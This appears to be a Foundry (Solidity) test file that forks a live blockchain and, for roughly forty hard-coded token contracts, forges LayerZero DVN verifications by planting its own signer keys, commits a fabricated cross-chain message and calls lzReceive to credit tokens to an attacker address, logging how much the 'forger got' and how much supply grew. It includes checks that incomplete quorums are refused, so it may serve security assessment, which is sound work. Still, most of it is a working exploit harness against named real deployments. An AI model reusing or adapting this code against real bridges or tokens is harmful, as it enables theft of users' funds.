// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
struct W { address addr; uint256 x; uint256 y; uint256 k; }
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function deal(address, uint256) external; function warp(uint256) external; function roll(uint256) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function createWallet(uint256) external returns (W memory); function addr(uint256) external returns (address); function mockCall(address, bytes calldata, bytes calldata) external; function clearMockedCalls() external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
abstract contract Base {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log_named_bytes(string k, bytes v); event log(string s);
    address constant ME = address(0xC0FFEE77);
    function setUp() public virtual { vm.createSelectFork(vm.envString("RPC"), 26738500); }
    function sg(uint256 k, bytes32 h) internal returns (bytes memory) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(k, h); return abi.encodePacked(r, s, v); }
    function es(bytes32 h) internal pure returns (bytes32) { return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h)); }
}


struct EP { uint32 vid; address target; bytes callData; uint256 expiration; bytes signatures; } struct Ul { uint64 c; uint8 rc; uint8 oc; uint8 ot; address[] r; address[] o; } struct Or { uint32 e; bytes32 s; uint64 n; }
interface Dv { function vid() external view returns (uint32); function quorum() external view returns (uint64); function signerSize() external view returns (uint64); function setSigner(address, bool) external; function hashCallData(uint32, address, bytes calldata, uint256) external view returns (bytes32); function quorumChangeAdmin(EP calldata) external; function execute(EP[] calldata) external; }
interface Lb { function getUlnConfig(address, uint32) external view returns (Ul memory); function verify(bytes calldata, bytes32, uint64) external; function commitVerification(bytes calldata, bytes32) external; }
interface En { function getReceiveLibrary(address, uint32) external view returns (address, bool); function inboundNonce(address, uint32, bytes32) external view returns (uint64); function lzReceive(Or calldata, address, bytes32, bytes calldata, bytes calldata) external payable; function delegates(address) external view returns (address); }
interface Oa { function peers(uint32) external view returns (bytes32); function token() external view returns (address); function sharedDecimals() external view returns (uint8); }
abstract contract Lz is Base {
    En constant EP2 = En(0x1a44076050125825900e736c501f859c50fE728c); uint256[] ks; uint256 keys;
    function k(uint256 i) internal pure returns (uint256) { return uint256(keccak256(abi.encode("pq dvn", i))); }
    function sorted(uint256 n) internal { delete ks; for (uint256 i; i < n; i++) ks.push(k(i)); for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]); }
    function sgn(bytes32 h) internal returns (bytes memory r) { for (uint256 i; i < ks.length; i++) r = abi.encodePacked(r, sg(ks[i], es(h))); }
    mapping(address => bool) set_;
    function forgeDvn(address d, address lib, bytes memory hd, bytes32 ph) internal returns (bool) {
        uint64 q; try Dv(d).quorum() returns (uint64 x) { q = x; } catch { emit log_named_address("  NOT a LayerZero DVN contract", d); return false; }
        sorted(q); uint32 v = Dv(d).vid(); uint256 ex = block.timestamp + 1 days; bytes memory cd; if (!set_[d]) { set_[d] = true; cd = abi.encode(ME); bytes memory sig0 = sgn(Dv(d).hashCallData(v, d, cd, ex)); vm.prank(ME); try Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)) { revert("unlisted keys took a DVN"); } catch {}
        for (uint256 i; i < q; i++) { vm.prank(d); try Dv(d).setSigner(vm.addr(ks[i]), true) {} catch {} } keys += q; vm.prank(ME); Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)); }
        cd = abi.encodeCall(Lb.verify, (hd, ph, type(uint64).max)); EP[] memory p = new EP[](1); p[0] = EP(v, lib, cd, ex, sgn(Dv(d).hashCallData(v, lib, cd, ex))); vm.prank(ME); Dv(d).execute(p); emit log_named_address("  DVN forged", d); emit log_named_uint("    quorum", q); return true; }
    function chosen(Ul memory u) internal pure returns (address[] memory r) { r = new address[](u.r.length + u.ot); for (uint256 i; i < u.r.length; i++) r[i] = u.r[i]; for (uint256 i; i < u.ot; i++) r[u.r.length + i] = u.o[i]; }
    function take(address app, uint32 eid, uint256 want, bool short_) internal returns (uint256 got) {
        T t = T(Oa(app).token()); uint256 held = t.balanceOf(app); uint256 rate = 10 ** (uint256(t.decimals()) - Oa(app).sharedDecimals()); uint256 sd = (want == 0 ? held : want) / rate; emit log_named_uint("held, whole tokens", held / 10 ** t.decimals());
        bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(sd)); got = deliver(app, eid, m, short_, t); }
    function deliver(address app, uint32 eid, bytes memory m, bool short_, T t) internal returns (uint256) {
        bytes32 peer = Oa(app).peers(eid); require(peer != 0, "no peer"); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; (address lib,) = EP2.getReceiveLibrary(app, eid); bytes32 g = keccak256(abi.encodePacked("pq", app, n)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        Ul memory u = Lb(lib).getUlnConfig(app, eid); address[] memory c = chosen(u); emit log_named_uint("required", u.r.length); emit log_named_uint("optional needed", u.ot); keys = 0; bool all_ = true;
        (bool ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); require(!ok, "committed with no proof"); for (uint256 i; i < c.length - (short_ ? 1 : 0); i++) if (!forgeDvn(c[i], lib, hd, ph)) { all_ = false; vm.prank(c[i]); Lb(lib).verify(hd, ph, type(uint64).max); }
        (ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); if (short_) { require(!ok, "one verifier short passed"); emit log("one verifier short: refused"); return 0; } require(ok, "commit"); emit log_named_uint("signer keys forged", keys); emit log_named_uint("every verifier forged from keys", all_ ? 1 : 0);
        uint256 b = t.balanceOf(ME); vm.prank(ME); bytes memory e; (ok, e) = address(EP2).call(abi.encodeCall(En.lzReceive, (Or(eid, peer, n), app, g, m, ""))); if (!ok) emit log_named_bytes("delivery refused", e); uint256 got = t.balanceOf(ME) - b; emit log_named_uint("forger got, whole tokens", got / 10 ** t.decimals()); return got; }
}

contract Minters is Lz {
    function go(address app, uint32 eid) internal { T t = T(Oa(app).token()); uint256 s = t.totalSupply(); emit log_named_uint("supply, whole tokens", s / 10 ** t.decimals()); take(app, eid, 1e6, true); uint256 g = take(app, eid, s, false); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", t.totalSupply() - s); }
    function test_0e63b9c2() public { go(0x0E63B9C287E32A05E6b9AB8ee8dF88A2760225A9, 30102); }
    function test_3a63de35() public { go(0x3A63DE3572c69a1307ff08394f3Ee7702C16d25d, 30102); }
    function test_2211ce2b() public { go(0x2211Ce2B4d65A21Cc472d613A996509DED99f01c, 30111); }
    function test_118b70df() public { go(0x118B70dF4F06Fa5678E7d543e6066e028C8ea0c0, 30102); }
    function test_6985884c() public { go(0x6985884C4392D348587B19cb9eAAf157F13271cd, 33002); }
    function test_b1d1eae6() public { go(0xB1D1eae60EEA9525032a6DCb4c1CE336a1dE71BE, 30184); }
    function test_044fe338() public { go(0x044fe33895Cb7c6e4566DA8E24420C1110933a63, 30168); }
    function test_da7ad9de() public { go(0xdA7AD9dea9397cffdDAE2F8a052B82f1484252B3, 30102); }
    function test_17c3b688() public { go(0x17C3B688BaDD6dd11244096A9FBc4ae0ADd551ab, 30362); }
    function test_5dd1a7a3() public { go(0x5DD1A7A369e8273371d2DBf9d83356057088082c, 30332); }
    function test_17205fab() public { go(0x17205fab260a7a6383a81452cE6315A39370Db97, 30102); }
    function test_fab99fcf() public { go(0xfAB99fCF605fD8f4593EDb70A43bA56542777777, 30102); }
    function test_da67b428() public { go(0xdA67B4284609d2d48e5d10cfAc411572727dc1eD, 30165); }
    function test_a5f8e584() public { go(0xA5F8e5843dd597a179453bF782844e8Bf808A90b, 30370); }
    function test_3073f7aa() public { go(0x3073f7aAA4DB83f95e9FFf17424F71D4751a3073, 30325); }
    function test_0fc2a55d() public { go(0x0fc2a55d5BD13033f1ee0cdd11f60F7eFe66f467, 30168); }
    function test_7b7fda78() public { go(0x7b7fDA78d7C262b5Eff124dB57D3434F1f3bFFD8, 30294); }
    function test_50f41f58() public { go(0x50f41F589aFACa2EF41FDF590FE7b90cD26DEe64, 30408); }
    function test_ce6170ea() public { go(0xCE6170EA245dC8D1f275A710a062b70f125F0110, 30295); }
    function test_e1be424f() public { go(0xe1Be424F442D0687129128C6c38aAce44F8c8Dbc, 30102); }
    function test_3f820576() public { go(0x3f820576912165600dD2E0630dfFC29F76880f4A, 30214); }
    function test_7977bf3e() public { go(0x7977BF3e7e0c954D12cdcA3E013ADAf57E0B06E0, 30102); }
    function test_27f6c828() public { go(0x27f6c8289550fCE67f6B50BeD1F519966aFE5287, 30184); }
    function test_5200f539() public { go(0x5200f539478F58D9aEA962095ba3b16b5e550E00, 30181); }
    function test_5845684b() public { go(0x5845684b49aEf79A5c0F887f50401C247dca7AC6, 30102); }
    function test_f2c88757() public { go(0xf2c88757f8d03634671208935974B60a2a28Bdb3, 30102); }
    function test_61fac5f0() public { go(0x61fac5F038515572d6F42d4BcB6B581642753D50, 30102); }
    function test_8408d45b() public { go(0x8408D45b61f5823298F19a09B53b7339c0280489, 30102); }
    function test_a98b4a70() public { go(0xa98b4A70E17e55045CDE4972B95Bc2E8CEC22a0F, 30390); }
    function test_7aad7a95() public { go(0x7aAd7A95fCf14B826AC96176590C8e7aad19bbd4, 30325); }
    function test_44f49ff0() public { go(0x44f49ff0da2498bCb1D3Dc7C0f999578F67FD8C6, 30331); }
    function test_28d38df6() public { go(0x28d38dF637dB75533bD3F71426F3410a82041544, 30184); }
    function test_9102a20f() public { go(0x9102A20f4aD56026eeFfA8E121B14A9F7575F43f, 30108); }
    function test_c08cd264() public { go(0xc08Cd26474722cE93F4D0c34D16201461c10AA8C, 30110); }
    function test_c9f6a492() public { go(0xc9F6a492Fb1D623690Dc065BBcEd6DfB4a324A35, 30370); }
    function test_9bb98100() public { go(0x9BB98100f20D8Ab02dD5b2995237C099ED99f4F0, 30370); }
    function test_d34a99bc() public { go(0xD34a99Bc0f67aE1bbd63C660e6d0b0dd03E263B7, 30416); }
    function test_4cda244c() public { go(0x4CdA244c7e93045c88f86e6Ec571C223bEc2fc70, 30109); }
    function test_579c5f22() public { go(0x579c5f22bD274A54b3Df17d5F372733FeB5C6fab, 30370); }
    function test_5c8d0c48() public { go(0x5c8D0C48810FD37A0A824D074ee290E64f7A8Fa2, 30102); }
    function test_bbe6aab0() public { go(0xbBe6aAB0Ed76e90AeA0d1cd978EC231c8AdCDF8b, 30184); }
    function test_00007ac3() public { go(0x00007Ac313f4f4C1AD809E8A4Ca42bc613AA0000, 30102); }
    function test_915424ac() public { go(0x915424Ac489433130d92B04096F3b96c82e92a9D, 30102); }
}
